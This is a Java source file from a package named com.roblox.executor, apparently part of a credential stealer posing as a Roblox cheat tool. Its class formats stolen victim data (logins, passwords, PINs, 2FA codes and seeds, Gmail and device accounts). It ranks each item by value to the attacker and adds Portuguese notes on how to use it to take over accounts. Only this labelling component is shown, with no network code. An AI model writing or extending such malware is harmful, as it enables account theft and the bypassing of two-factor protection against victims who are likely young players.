package com.roblox.executor;

public final class Etiqueta {

    public static final String LOGIN = "LOGIN COMPLETO";
    public static final String SENHA = "SENHA";
    public static final String USUARIO = "USUARIO";
    public static final String PIN = "PIN";
    public static final String CODIGO = "CODIGO 2FA";
    public static final String SEMENTE = "SEMENTE 2FA";
    public static final String GMAIL = "GMAIL";
    public static final String CONTAS = "CONTAS DO APARELHO";

    private Etiqueta() { }

    public static String titulo(String tipo, String app) {
        String t = tipo == null ? "DADO" : tipo;
        String a = app == null || app.isEmpty() ? "Aparelho" : app;
        return "[" + t + "] " + a;
    }

    public static String valor(String tipo) {
        if (tipo == null) return "BAIXO";
        switch (tipo) {
            case LOGIN:
            case SEMENTE:
            case SENHA:
                return "ALTO";
            case PIN:
            case CODIGO:
            case GMAIL:
            case CONTAS:
                return "MEDIO";
            default:
                return "BAIXO";
        }
    }

    public static String uso(String tipo) {
        if (tipo == null) return "contexto";
        switch (tipo) {
            case LOGIN:
                return "usuario e senha juntos, entre direto";
            case SENHA:
                return "senha capturada, use com o usuario do bloco";
            case USUARIO:
                return "usuario ou e-mail da vitima";
            case PIN:
                return "PIN parental ou de conta";
            case CODIGO:
                return "codigo de 2FA do momento";
            case SEMENTE:
                return "gera codigo 2FA pra sempre, nao expira";
            case GMAIL:
                return "recuperacao de conta";
            case CONTAS:
                return "contas logadas no aparelho";
            default:
                return "contexto";
        }
    }

    public static String corpo(String tipo, String app, String conta, String dados) {
        StringBuilder s = new StringBuilder();
        s.append(titulo(tipo, app)).append('\n');
        if (conta != null && !conta.isEmpty()) s.append("CONTA: ").append(conta).append('\n');
        s.append("PARA QUE SERVE: ").append(uso(tipo)).append('\n');
        s.append("VALOR: ").append(valor(tipo)).append('\n');
        s.append("====================\n");
        s.append(dados == null ? "" : dados);
        return s.toString();
    }
}
